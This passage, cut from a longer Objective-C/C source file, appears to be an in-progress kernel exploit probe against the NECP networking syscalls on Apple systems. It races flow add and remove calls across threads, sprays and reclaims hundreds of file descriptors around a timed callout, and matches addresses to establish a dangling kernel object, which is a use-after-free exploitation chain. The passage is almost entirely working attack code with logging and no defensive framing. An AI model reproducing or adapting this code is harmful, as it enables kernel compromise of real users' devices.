                [[ProbeLog shared] log:@"probe46: B%d STAGEB_READ_ERR err1=%d ch1=%d err2=%d ch2=%d -> HARDEN added4=%d fail=%d fdA left open -> next attempt t=%.3f",
                    attempt, re1, ch1, re2, ch2, hadd, hfail, vnl_now() - ta];
                usleep(150000);
                continue;
            }
            int Dcls = -1;
            if (det_mapped && det_fire < 0) Dcls = 0;
            else if (det_fire >= 9.5 && det_fire < 11.25) Dcls = 1;
            else if (det_fire >= 11.25 && det_fire < 12.75) Dcls = 2;
            else if (det_fire >= 12.75 && det_fire < 14.9) Dcls = 3;
            [[ProbeLog shared] log:@"probe46: B%d STAGEB_RESULT det_fire=%.3f mapped=%d Dcls=%d (D1 9.5-11.25, D2 11.25-12.75, D3 12.75-14.9, nofire=D0/surplus); r1=%08x r2=%08x",
                attempt, det_fire, det_mapped, Dcls, p45_head(r_a1), p45_head(r_a2)];

            if (Dcls == 2 || Dcls == 3) {
                // Normalize D=2 (target exactly 1 lost decrement) or D=3 (target 2).
                // Keep 2 guard flows so base K=4, stored>=3 for D<=3 while rounds run.
                int np_ok = 0, np_fail = 0;
                errno = 0; if (p26_remove_flow(fd, r_a1) == 0) np_ok++; else np_fail++;
                errno = 0; if (p26_remove_flow(fd, r_a2) == 0) np_ok++; else np_fail++;
                uint8_t g1[16], g2[16];
                memset(g1, 0, 16); memset(g2, 0, 16);
                int g_ok = 0, g_fail = 0;
                {
                    int tg1[3] = { tail[6], tail[5], 400 };
                    int tg2[3] = { tail[5], tail[6], 401 };
                    int cg1 = -1, cg2 = -1, eg1 = 0, eg2 = 0;
                    uint8_t b[60];
                    if (p44_add_flow_try(fd, (const uint8_t *)pool, tg1, 3, b, &cg1, &eg1) == 0) {
                        memcpy(g1, b + 16, 16); g_ok++;
                    } else { g_fail++; [[ProbeLog shared] log:@"probe46: B%d GUARD1 FAILED errno=%d", attempt, eg1]; }
                    b[0] = 0;
                    if (p44_add_flow_try(fd, (const uint8_t *)pool, tg2, 3, b, &cg2, &eg2) == 0) {
                        memcpy(g2, b + 16, 16); g_ok++;
                    } else { g_fail++; [[ProbeLog shared] log:@"probe46: B%d GUARD2 FAILED errno=%d", attempt, eg2]; }
                }
                int nrounds = (Dcls == 2) ? 15 : 30;
                [[ProbeLog shared] log:@"probe46: B%d NORM_PREP Dcls=%d removed_protect2=%d/%d guards=%d/%d fail=%d rounds=%d (base K=4) t=%.3f",
                    attempt, Dcls, np_ok, np_fail, g_ok, g_fail, nrounds, vnl_now() - ta];
                if (np_fail != 0 || g_fail != 0) {
                    [[ProbeLog shared] log:@"probe46: B%d NORM_PREP failed -> abort leaving fd open", attempt];
                    return;
                }
                static const int delays_us[10] = { 0, 10, 20, 30, 50, 75, 100, 150, 200, 300 };
                for (int nr = 0; nr < nrounds; nr++) {
                    int train_idx = 600 + nr;
                    int single_idx = 700 + nr;
                    int train_add = 0, train_fail = 0;
                    for (int k = 0; k < 64; k++) {
                        uint8_t b[60];
                        errno = 0;
                        if (p26_add_flow(fd, pool[train_idx], b) == 0) train_add++; else train_fail++;
                    }
                    uint8_t single_reg[16];
                    memset(single_reg, 0, 16);
                    {
                        uint8_t b[60];
                        errno = 0;
                        long sf1 = p26_add_flow(fd, pool[single_idx], b);
                        if (sf1 == 0 && p26_uuid_nonzero(b + 16)) memcpy(single_reg, b + 16, 16);
                    }
                    int delay = delays_us[nr % 10];
                    struct p43_norm_arg na;
                    struct p43_norm_arg nb;
                    memset(&na, 0, sizeof(na));
                    memset(&nb, 0, sizeof(nb));
                    double tb = vnl_now() + 0.0008;
                    na.fd = fd; na.mode = 0; memcpy(na.id, pool[train_idx], 16); na.start_at = tb;
                    nb.fd = fd; nb.mode = 1; memcpy(nb.id, single_reg, 16); nb.start_at = tb + delay * 1e-6;
                    pthread_t nta, ntb;
                    int sa = 0, sb = 0;
                    if (train_add > 0) sa = (pthread_create(&nta, NULL, p43_norm_thread, &na) == 0);
                    if (p26_uuid_nonzero(single_reg)) sb = (pthread_create(&ntb, NULL, p43_norm_thread, &nb) == 0);
                    if (sa) pthread_join(nta, NULL);
                    if (sb) pthread_join(ntb, NULL);
                    if ((nr % 5) == 0 || nr == nrounds - 1 || na.err != 0 || nb.err != 0) {
                        [[ProbeLog shared] log:@"probe46: B%d NORM_ROUND %d delay=%d train=%d/64 single=%d sa=%d ra=%ld/%d da_us=%.0f sb=%d rb=%ld/%d db_us=%.0f t=%.3f",
                            attempt, nr, delay, train_add, p26_uuid_nonzero(single_reg), sa, na.ret, na.err, na.dt * 1e6,
                            sb, nb.ret, nb.err, nb.dt * 1e6, vnl_now() - ta];
                    }
                }
                // drop guards -> K=2 (D in 0..3: stored=4-D >=1, no free)
                errno = 0; if (p26_remove_flow(fd, g1) == 0) np_ok++; else np_fail++;
                errno = 0; if (p26_remove_flow(fd, g2) == 0) np_ok++; else np_fail++;
                [[ProbeLog shared] log:@"probe46: B%d NORM_ROUNDS_DONE rounds=%d guards_dropped_ok=%d fail=%d (K=2) t=%.3f",
                    attempt, nrounds, np_ok, np_fail, vnl_now() - ta];
                if (np_fail != 0) {
                    [[ProbeLog shared] log:@"probe46: B%d NORM guard removal error -> abort leaving fd open", attempt];
                    return;
                }
                // one D1-only read after all normalization rounds
                uint8_t sregn[16];
                uint64_t su_norm = 0;
                memset(sregn, 0, 16);
                long nf = -1, nrm = -1;
                {
                    uint8_t b[60];
                    errno = 0;
                    nf = p26_add_flow(sfd, scid, b);
                    if (nf == 0) {
                        memcpy(&su_norm, b + 52, 8);
                        memcpy(sregn, b + 16, 16);
                    }
                }
                if (nf == 0 && p26_uuid_nonzero(sregn)) {
                    errno = 0;
                    nrm = p26_remove_flow(sfd, sregn);
                }
                int norm_region0 = (su_norm != 0) ? p26_region_mapped(su_norm) : -999;
                [[ProbeLog shared] log:@"probe46: B%d NORM_DETECTOR add_flow=%ld su=%llu remove_flow=%ld region0=%d",
                    attempt, nf, su_norm, nrm, norm_region0];
                if (nf != 0 || nrm != 0 || su_norm == 0 || norm_region0 != 1) {
                    [[ProbeLog shared] log:@"probe46: B%d NORM_DETECTOR failed -> abort leaving fds open", attempt];
                    return;
                }
                (void)p26_remove_bogus(fd);
                double t_n0 = vnl_now();
                uint8_t r_prot[16];
                memset(r_prot, 0, 16);
                int prot_err = 0;
                {
                    int tp[4] = { tail[6], tail[5], 400, 401 };
                    int cp = -1, ep = 0;
                    uint8_t b[60];
                    if (p44_add_flow_try(fd, (const uint8_t *)pool, tp, 4, b, &cp, &ep) == 0) memcpy(r_prot, b + 16, 16);
                    else { prot_err = 1; [[ProbeLog shared] log:@"probe46: B%d NORM_PROTECT FAILED errno=%d", attempt, ep]; }
                }
                double nfire = -1.0;
                for (;;) {
                    double e = vnl_now() - t_n0;
                    if (!p26_region_mapped(su_norm)) { nfire = e; break; }
                    if (e >= 11.4) break;
                    usleep(20000);
                }
                int nmapped = p26_region_mapped(su_norm);
                if (nfire >= 0 || !nmapped) {
                    if (nfire < 0) nfire = vnl_now() - t_n0;
                    usleep(200000);
                }
                int d1hit = (nfire >= 9.5 && nfire < 11.25) ? 1 : 0;
                if (p26_uuid_nonzero(r_prot)) (void)p26_remove_flow(fd, r_prot);
                [[ProbeLog shared] log:@"probe46: B%d NORM_READ det_fire=%.3f mapped=%d d1=%d prot_err=%d t=%.3f",
                    attempt, nfire, nmapped, d1hit, prot_err, vnl_now() - ta];
                if (d1hit && !prot_err) {
                    [[ProbeLog shared] log:@"probe46: B%d NORM_OK -> D=1 confirmed candidate; go to CONFIRM (K=2, sfd freed)", attempt];
                    Dcls = 1;
                } else {
                    int hadd = 0, hfail = 0;
                    for (int hi = 3; hi < 7; hi++) {
                        uint8_t hb[60];
                        errno = 0;
                        if (p26_add_flow(fd, pool[hi], hb) == 0) hadd++; else hfail++;
                    }
                    if (sfd >= 0) close(sfd);
                    [[ProbeLog shared] log:@"probe46: B%d NORM_FAIL -> HARDEN added4=%d fail=%d fdA left open -> next attempt t=%.3f",
                        attempt, hadd, hfail, vnl_now() - ta];
                    usleep(150000);
                    continue;
                }
            }
            if (Dcls != 1) {
                int hadd = 0, hfail = 0;
                for (int hi = 3; hi < 7; hi++) {
                    uint8_t hb[60];
                    errno = 0;
                    if (p26_add_flow(fd, pool[hi], hb) == 0) hadd++; else hfail++;
                }
                if (sfd >= 0) close(sfd);
                [[ProbeLog shared] log:@"probe46: B%d READ_NOT_D1 Dcls=%d det_fire=%.3f -> HARDEN added4=%d fail=%d fdA left open -> next attempt t=%.3f",
                    attempt, Dcls, det_fire, hadd, hfail, vnl_now() - ta];
                usleep(150000);
                continue;
            }

            // 6) CONFIRM D=1 with an independent second window before closing: remove the two
            //    read-added flows (K=4 -> K=2; D1 stored 5->3, D0 6->4), turn sfd into a fresh
            //    detector (add flow -> s3, remove flow -> s2), arm bogus at K=2, and require a
            //    second fire in [9.5,11.3). External-callout false D1 usually disappears here.
            int cr_ok = 0, cr_fail = 0;
            double t_cr = vnl_now();
            errno = 0; if (p26_remove_flow(fd, r_a1) == 0) cr_ok++; else cr_fail++;
            errno = 0; if (p26_remove_flow(fd, r_a2) == 0) cr_ok++; else cr_fail++;
            [[ProbeLog shared] log:@"probe46: B%d CONFIRM_PREP removed2=%d fail=%d (K=2 keep anchor+adder5) dt_ms=%.2f",
                attempt, cr_ok, cr_fail, (vnl_now() - t_cr) * 1000.0];
            if (cr_fail != 0) {
                [[ProbeLog shared] log:@"probe46: B%d CONFIRM_PREP failed -> abort leaving fd open", attempt];
                return;
            }
            uint8_t sreg2[16];
            uint64_t su_det2 = 0;
            memset(sreg2, 0, 16);
            long sf2 = -1, srm2 = -1;
            int srme2 = 0;
            {
                uint8_t b[60];
                errno = 0;
                sf2 = p26_add_flow(sfd, scid, b);
                if (sf2 == 0) {
                    memcpy(&su_det2, b + 52, 8);
                    memcpy(sreg2, b + 16, 16);
                }
            }
            if (sf2 == 0 && p26_uuid_nonzero(sreg2)) {
                errno = 0;
                srm2 = p26_remove_flow(sfd, sreg2);
                srme2 = errno;
            }
            int det2_region0 = (su_det2 != 0) ? p26_region_mapped(su_det2) : -999;
            [[ProbeLog shared] log:@"probe46: B%d CONFIRM_DETECTOR add_flow=%ld su=%llu remove_flow=%ld e=%d region0=%d",
                attempt, sf2, su_det2, srm2, srme2, det2_region0];
            if (sf2 != 0 || srm2 != 0 || su_det2 == 0) {
                [[ProbeLog shared] log:@"probe46: B%d confirmation detector failed -> abort leaving fd open", attempt];
                return;
            }
            (void)p26_remove_bogus(fd);
            double t_c0 = vnl_now();
            uint8_t r_b1[16], r_b2[16];
            memset(r_b1, 0, 16);
            memset(r_b2, 0, 16);
            int read_err2 = 0;
            {
                int tb1[4] = { tail[6], tail[5], 400, 401 };
                int tb2[4] = { tail[5], tail[6], 402, 403 };
                int cb1 = -1, cb2 = -1, eb1 = 0, eb2 = 0;
                uint8_t b[60];
                if (p44_add_flow_try(fd, (const uint8_t *)pool, tb1, 4, b, &cb1, &eb1) == 0) memcpy(r_b1, b + 16, 16);
                else { read_err2 = 1; [[ProbeLog shared] log:@"probe46: B%d CONFIRM_ADD1 FAILED errno=%d", attempt, eb1]; }
                b[0] = 0;
                if (p44_add_flow_try(fd, (const uint8_t *)pool, tb2, 4, b, &cb2, &eb2) == 0) memcpy(r_b2, b + 16, 16);
                else { read_err2 = 1; [[ProbeLog shared] log:@"probe46: B%d CONFIRM_ADD2 FAILED errno=%d", attempt, eb2]; }
            }
            double det_fire2 = -1.0;
            for (;;) {
                double e = vnl_now() - t_c0;
                if (!p26_region_mapped(su_det2)) { det_fire2 = e; break; }
                if (e >= 11.4) break;
                usleep(20000);
            }
            int det2_mapped = p26_region_mapped(su_det2);
            if (det_fire2 >= 0 || !det2_mapped) {
                if (det_fire2 < 0) det_fire2 = vnl_now() - t_c0;
                usleep(200000);
            }
            int confirmed = (det_fire2 >= 9.5 && det_fire2 < 11.25) ? 1 : 0;
            if (read_err2 || !p26_uuid_nonzero(r_b1) || !p26_uuid_nonzero(r_b2)) read_err2 = 1;
            [[ProbeLog shared] log:@"probe46: B%d CONFIRM_RESULT det_fire=%.3f mapped=%d confirmed=%d read_err2=%d",
                attempt, det_fire2, det2_mapped, confirmed, read_err2];
            if (!confirmed || read_err2) {
                int hadd = 0, hfail = 0;
                for (int hi = 3; hi < 7; hi++) {
                    uint8_t hb[60];
                    errno = 0;
                    if (p26_add_flow(fd, pool[hi], hb) == 0) hadd++; else hfail++;
                }
                if (sfd >= 0) close(sfd);
                [[ProbeLog shared] log:@"probe46: B%d CONFIRM_FAIL det_fire=%.3f -> HARDEN added4=%d fail=%d fdA left open -> next attempt t=%.3f",
                    attempt, det_fire2, hadd, hfail, vnl_now() - ta];
                usleep(150000);
                continue;
            }

            // 7) confirmed D=1: remove the 2 protection flows added for the confirmation
            //    window (K=4 -> K=2; D1 stored 5->3, no free). fdA then has anchor tail[6] +
            //    adder5 tail[5]; add the remaining 133 lower-client flows to reach 135.
            int cr2_ok = 0, cr2_fail = 0;
            double t_cr2 = vnl_now();
            errno = 0; if (p26_remove_flow(fd, r_b1) == 0) cr2_ok++; else cr2_fail++;
            errno = 0; if (p26_remove_flow(fd, r_b2) == 0) cr2_ok++; else cr2_fail++;
            [[ProbeLog shared] log:@"probe46: B%d CONFIRM_K2 removed2=%d fail=%d (K=2) dt_ms=%.2f",
                attempt, cr2_ok, cr2_fail, (vnl_now() - t_cr2) * 1000.0];
            if (cr2_fail != 0) {
                [[ProbeLog shared] log:@"probe46: B%d CONFIRM_K2 failed -> abort leaving fd open", attempt];
                return;
            }
            int rb_ok = 0, rb_fail = 0;
            double t_rb = vnl_now();
            {
                for (int c = 0; c < P26_BALL_CLIENTS; c++) {
                    int rc = 1 + (int)(((long long)c * (tail[0] - 2)) / (P26_BALL_CLIENTS - 1));
                    if (rc >= tail[0]) rc = tail[0] - 1;
                    for (int kk = 0; kk < P26_BALL_FLOWS; kk++) {
                        uint8_t bb[60];
                        if (p26_add_flow(fd, pool[rc], bb) == 0) rb_ok++; else rb_fail++;
                    }
                }
                for (int i = 0; i < 5; i++) {
                    uint8_t bb[60];
                    if (p26_add_flow(fd, pool[tail[i]], bb) == 0) rb_ok++; else rb_fail++;
                }
            }
            [[ProbeLog shared] log:@"probe46: B%d REBUILT added ok=%d fail=%d total=%d (expect 133 added / 135 total) dt_ms=%.2f t=%.3f",
                attempt, rb_ok, rb_fail, rb_ok + rb_fail + 2, (vnl_now() - t_rb) * 1000.0, vnl_now() - ta];
            if (rb_ok != 133 || rb_fail != 0) {
                [[ProbeLog shared] log:@"probe46: B%d rebuild mismatch -> abort leaving fd open", attempt];
                return;
            }

            // 7) stage 512 fresh burst fds+clients (pre-close, active==NULL)
            int nb = 0;
            double t_stage0 = vnl_now();
            for (int i = 0; i < P26_SPRAY_CAP; i++) {
                g_p30_fds[i] = -1;
                g_p30_ready[i] = 0;
                memset(g_p30_regids[i], 0, 16);
                errno = 0;
                long s = syscall(SYS_NECP_OPEN, 0);
                if (s < 0) {
                    if (errno == EMFILE || errno == ENFILE) break;
                    usleep(50);
                    continue;
                }
                int bfd = (int)s;
                uint8_t cid[16];
                long r = p26_add_client(bfd, cid);
                if (r == 0 && p26_uuid_nonzero(cid)) {
                    g_p30_fds[i] = bfd;
                    memcpy(g_p30_cids[i], cid, 16);
                    g_p30_ready[i] = 1;
                    nb++;
                } else {
                    close(bfd);
                }
            }
            [[ProbeLog shared] log:@"probe46: B%d STAGE burst fds=%d dt=%.3f t=%.3f", attempt, nb, vnl_now() - t_stage0, vnl_now() - ta];
            if (nb < 16) {
                [[ProbeLog shared] log:@"probe46: B%d stage too few -> abort (fdA left open)", attempt];
                return;
            }

            // 8) gate burst + close(fdA)
            pthread_mutex_lock(&g_p26_gate_mu);
            g_p26_gate = 0;
            pthread_mutex_unlock(&g_p26_gate_mu);
            atomic_store(&g_p30_ok, 0);
            atomic_store(&g_p30_fail, 0);
            atomic_store(&g_p30_ready_threads, 0);
            static struct p30_barg bargs[P26_SPRAY_THREADS];
            pthread_t bthr[P26_SPRAY_THREADS];
            int bstarted = 0;
            int per = (nb + P26_SPRAY_THREADS - 1) / P26_SPRAY_THREADS;
            if (per < 1) per = 1;
            for (int i = 0; i < P26_SPRAY_THREADS; i++) {
                bargs[i].tid = i;
                bargs[i].per = per;
                bargs[i].fd_count = nb;
                bargs[i].sleep_us = 20;
                if (pthread_create(&bthr[i], NULL, p30_burst_worker, &bargs[i]) == 0) bstarted++;
            }
            [[ProbeLog shared] log:@"probe46: B%d FINAL threads=%d nb=%d per=%d sleep_us=20; gate + close(fdA) t=%.3f",
                attempt, bstarted, nb, per, vnl_now() - ta];
            for (int spin = 0; spin < 5000 && atomic_load(&g_p30_ready_threads) < bstarted; spin++) usleep(100);
            double t_close0 = vnl_now();
            p26_gate_set(1);
            close(fd);
            double t_close1 = vnl_now();
            [[ProbeLog shared] log:@"probe46: B%d CLOSE_RETURNED close_ms=%.2f t=%.3f", attempt, (t_close1 - t_close0) * 1000.0, vnl_now() - ta];
            for (int i = 0; i < bstarted; i++) pthread_join(bthr[i], NULL);
            long burst_ok = (long)atomic_load(&g_p30_ok);
            long burst_fail = (long)atomic_load(&g_p30_fail);
            [[ProbeLog shared] log:@"probe46: B%d FINAL joined ok=%ld fail=%ld close_ms=%.2f t=%.3f",
                attempt, burst_ok, burst_fail, (t_close1 - t_close0) * 1000.0, vnl_now() - ta];
            if (burst_ok != nb || burst_fail != 0) {
                [[ProbeLog shared] log:@"probe46: B%d burst flow mismatch -> abort leaving fds open", attempt];
                return;
            }

            // 9) Y-existence check after D=1 close+burst: add 1 flow per burst fd.
            //    normal fd: 1 flow stored3 +1 => stored4; absorbed-Y: stored2 +1 => stored3.
            //    Bogus REMOVE scanning all burst fds arms the global callout iff a stored==3 Y exists.
            int yadd_ok = 0, yadd_fail = 0;
            double t_yadd = vnl_now();
            memset(g_p43_addregs, 0, sizeof(g_p43_addregs));
            for (int i = 0; i < P26_SPRAY_CAP; i++) {
                if (g_p30_fds[i] < 0) continue;
                uint8_t b[60];
                errno = 0;
                long f = p26_add_flow(g_p30_fds[i], g_p30_cids[i], b);
                if (f == 0 && p26_uuid_nonzero(b + 16)) {
                    memcpy(g_p43_addregs[i], b + 16, 16);
                    yadd_ok++;
                } else {
                    yadd_fail++;
                }
            }
            [[ProbeLog shared] log:@"probe46: B%d YCHECK_ADD ok=%d fail=%d dt_ms=%.2f t=%.3f",
                attempt, yadd_ok, yadd_fail, (vnl_now() - t_yadd) * 1000.0, vnl_now() - ta];
            if (yadd_fail != 0) {
                [[ProbeLog shared] log:@"probe46: B%d YCHECK add failed -> abort leaving fds open", attempt];
                return;
            }
            uint8_t syreg[16];
            uint64_t su_y = 0;
            memset(syreg, 0, 16);
            long yf = -1, yr = -1;
            {
                uint8_t b[60];
                errno = 0;
                yf = p26_add_flow(sfd, scid, b);
                if (yf == 0) {
                    memcpy(&su_y, b + 52, 8);
                    memcpy(syreg, b + 16, 16);
                }
            }
            if (yf == 0 && p26_uuid_nonzero(syreg)) {
                errno = 0;
                yr = p26_remove_flow(sfd, syreg);
            }
            int yregion = (su_y != 0) ? p26_region_mapped(su_y) : -999;
            [[ProbeLog shared] log:@"probe46: B%d YCHECK_DETECTOR add_flow=%ld su=%llu remove_flow=%ld region0=%d",
                attempt, yf, su_y, yr, yregion];
            if (yf != 0 || yr != 0 || su_y == 0 || yregion != 1) {
                [[ProbeLog shared] log:@"probe46: B%d YCHECK detector failed -> abort leaving fds open", attempt];
                return;
            }
            for (int i = 0; i < P26_SPRAY_CAP; i++) {
                if (g_p30_fds[i] >= 0) (void)p26_remove_bogus(g_p30_fds[i]);
            }
            double t_y0 = vnl_now();
            double yfire = -1.0;
            for (;;) {
                double e = vnl_now() - t_y0;
                if (!p26_region_mapped(su_y)) { yfire = e; break; }
                if (e >= 11.4) break;
                usleep(20000);
            }
            int ymapped = p26_region_mapped(su_y);
            if (yfire >= 0 || !ymapped) {
                if (yfire < 0) yfire = vnl_now() - t_y0;
                usleep(200000);
            }
            int y_found = (yfire >= 9.5 && yfire < 11.25) ? 1 : 0;
            [[ProbeLog shared] log:@"probe46: B%d YCHECK_RESULT det_fire=%.3f mapped=%d y_found=%d",
                attempt, yfire, ymapped, y_found];
            if (!y_found) {
                // No provable Y: do NOT close burst fds (if Y merely deferred by external callout,
                // closing Y would panic). Harden every burst fd with +2 flows and end this run.
                int h2_ok = 0, h2_fail = 0;
                for (int i = 0; i < P26_SPRAY_CAP; i++) {
                    if (g_p30_fds[i] < 0) continue;
                    for (int k = 0; k < 2; k++) {
                        uint8_t b[60];
                        errno = 0;
                        if (p26_add_flow(g_p30_fds[i], g_p30_cids[i], b) == 0) h2_ok++; else h2_fail++;
                    }
                }
                if (sfd >= 0) close(sfd);
                [[ProbeLog shared] log:@"probe46: B%d YCHECK_NEG_HARDEN added2x512=%d fail=%d; burst fds left open; abort run -> export+reboot t=%.3f",
                    attempt, h2_ok, h2_fail, vnl_now() - ta];
                return;
            }

            // 10) Y exists: remove BOTH flows per burst fd (normal stored4->2, Y stored3->1),
            //     then arm promotion callout via sfd (freed by Y-check callout).
            int pr_ok = 0, pr_fail = 0;
            double t_pr = vnl_now();
            for (int i = 0; i < P26_SPRAY_CAP; i++) {
                if (g_p30_fds[i] < 0) continue;
                errno = 0;
                if (p26_remove_flow(g_p30_fds[i], g_p30_regids[i]) == 0) pr_ok++; else pr_fail++;
                errno = 0;
                if (p26_remove_flow(g_p30_fds[i], g_p43_addregs[i]) == 0) pr_ok++; else pr_fail++;
            }
            [[ProbeLog shared] log:@"probe46: B%d PROMO_REMOVE2 ok=%d fail=%d dt_ms=%.2f t=%.3f",
                attempt, pr_ok, pr_fail, (vnl_now() - t_pr) * 1000.0, vnl_now() - ta];
            if (pr_fail != 0) {
                [[ProbeLog shared] log:@"probe46: B%d PROMO_REMOVE2 failed -> abort leaving fds open", attempt];
                return;
            }
            uint8_t sbuf[60];
            errno = 0;
            long sf = p26_add_flow(sfd, scid, sbuf);
            int sfe = errno;
            [[ProbeLog shared] log:@"probe46: B%d PROMO_SENTINEL add_flow r=%ld e=%d (expected s3)", attempt, sf, sfe];
            if (sf != 0) {
                [[ProbeLog shared] log:@"probe46: B%d promotion sentinel add failed -> abort leaving fds open", attempt];
                return;
            }
            errno = 0;
            long armr = p26_remove_bogus(sfd);
            int arme = errno;
            double t_arm = vnl_now();
            [[ProbeLog shared] log:@"probe46: B%d PROMO_ARM sentinel bogus_r=%ld e=%d t=%.3f (callout due +10s..11s)",
                attempt, armr, arme, t_arm - ta];

            // 11) paced reclaim spray across callout window
            int reclaim_n = P31_RECLAIM_MAX;
            int avail = fd_budget - P26_SPRAY_CAP - 96;
            if (reclaim_n > avail) reclaim_n = avail;
            if (reclaim_n < 16) {
                [[ProbeLog shared] log:@"probe46: B%d reclaim budget too low avail=%d -> abort", attempt, avail];
                return;
            }
            g_p31_reclaim_count = reclaim_n;
            for (int i = 0; i < P31_RECLAIM_MAX; i++) {
                g_p31_rc_fds[i] = -1;
                g_p31_rc_ready[i] = 0;
                g_p31_rc_su[i] = 0;
            }
            struct p31_rarg rargs[P26_SPRAY_THREADS];
            pthread_t rth[P26_SPRAY_THREADS];
            int rstarted = 0;
            int rper = (reclaim_n + P26_SPRAY_THREADS - 1) / P26_SPRAY_THREADS;
            double reclaim_start = t_arm + 9.70;
            for (int i = 0; i < P26_SPRAY_THREADS; i++) {
                rargs[i].tid = i;
                rargs[i].per = rper;
                rargs[i].pace_us = 14000;
                rargs[i].start_at = reclaim_start;
                if (pthread_create(&rth[i], NULL, p31_reclaim_worker, &rargs[i]) == 0) rstarted++;
            }
            for (int i = 0; i < rstarted; i++) pthread_join(rth[i], NULL);
            double t_join = vnl_now();
            double wake = t_arm + 12.0;
            if (vnl_now() < wake) usleep((useconds_t)((wake - vnl_now()) * 1e6));
            int rc_ready = 0;
            for (int i = 0; i < reclaim_n; i++) { if (g_p31_rc_ready[i]) rc_ready++; }
            [[ProbeLog shared] log:@"probe46: B%d PROMO2 callout_wait_done rc_ready=%d/%d rthreads=%d join_t=%.3f t=%.3f",
                attempt, rc_ready, reclaim_n, rstarted, t_join - t_arm, vnl_now() - ta];
            if (rc_ready < 16) {
                [[ProbeLog shared] log:@"probe46: B%d reclaim too few -> abort", attempt];
                return;
            }

            // 12) identify Y/Z by ADD_FLOW uaddr same-page match with candidate su
            int found = -1, zidx = -1, scanned = 0, addfail = 0;
            uint64_t fu = 0, fsu = 0;
            uint8_t yreg[16];
            memset(yreg, 0, 16);
            long long mindiff = 0x7fffffffffffffffLL;
            int minj = -1;
            double t_id0 = vnl_now();
            for (int i = 0; i < P26_SPRAY_CAP && found < 0; i++) {
                if (g_p30_fds[i] < 0) continue;
                uint8_t b[60];
                errno = 0;
                long f = p26_add_flow(g_p30_fds[i], g_p30_cids[i], b);
                if (f != 0) { addfail++; continue; }
                scanned++;
                uint64_t u = 0;
                memcpy(&u, b + 52, 8);
                if (!u) continue;
                for (int j = 0; j < reclaim_n; j++) {
                    if (!g_p31_rc_ready[j]) continue;
                    uint64_t su = g_p31_rc_su[j];
                    if (!su || su == u) continue;
                    long long diff = (u > su) ? (long long)(u - su) : (long long)(su - u);
                    if (diff < mindiff) { mindiff = diff; minj = j; }
                    if ((u >> 12) == (su >> 12)) {
                        found = i; zidx = j; fu = u; fsu = su;
                        memcpy(yreg, b + 16, 16);
                        [[ProbeLog shared] log:@"probe46: B%d MATCH Y=%d Z=%d uaddr=%llu suZ=%llu diff=%lld samepage=1 scanned=%d t=%.3f",
                            attempt, found, zidx, fu, fsu, diff, scanned, vnl_now() - ta];
                        break;
                    }
                }
            }
            [[ProbeLog shared] log:@"probe46: B%d IDENT done scanned=%d addfail=%d found=%d mindiff=%lld minj=%d dt_ms=%.2f",
                attempt, scanned, addfail, found, mindiff, minj, (vnl_now() - t_id0) * 1000.0];

            if (found >= 0) {
                int yfd = g_p30_fds[found];
                int zfd = g_p31_rc_fds[zidx];
                double t6 = vnl_now();
                if (zfd >= 0) {
                    close(zfd);
                    g_p31_rc_fds[zidx] = -1;
                }
                [[ProbeLog shared] log:@"probe46: B%d ORPHAN closed owner fdZ=%d (candidate %d) t=%.3f",
                    attempt, zfd, zidx, vnl_now() - ta];
                errno = 0;
                long rf = p26_remove_flow(yfd, yreg);
                int rfe = errno;
                double t7 = vnl_now();
                [[ProbeLog shared] log:@"probe46: B%d DANGLING_ACTIVE_READY fdY=%d Y=%d Z=%d remove_flowY r=%ld e=%d uaddr=%llu suZ=%llu remove_ms=%.2f t=%.3f (fdY left open)",
                    attempt, yfd, found, zidx, rf, rfe, fu, fsu, (t7 - t6) * 1000.0, vnl_now() - ta];
                if (rf != 0) {
                    [[ProbeLog shared] log:@"probe46: B%d remove_flowY failed; dangling state NOT established cleanly", attempt];
                }
                return;
            }

            // no match: cleanup current attempt (S, candidates, burst fds); abandoned fdAs stay open
            if (sfd >= 0) close(sfd);
            int rc_closed = 0;
            for (int i = 0; i < reclaim_n; i++) {
                if (g_p31_rc_fds[i] >= 0) { close(g_p31_rc_fds[i]); g_p31_rc_fds[i] = -1; rc_closed++; }
            }
            int b_closed = 0;
            for (int i = 0; i < P26_SPRAY_CAP; i++) {
                if (g_p30_fds[i] >= 0) { close(g_p30_fds[i]); g_p30_fds[i] = -1; b_closed++; }
            }
            [[ProbeLog shared] log:@"probe46: B%d NO_MATCH cleanup closed sentinel=1 rc=%d burst=%d -> next attempt t=%.3f",
                attempt, rc_closed, b_closed, vnl_now() - ta];
            usleep(150000);
        }
    }

    [[ProbeLog shared] log:@"probe46: all attempts completed without match"];
}
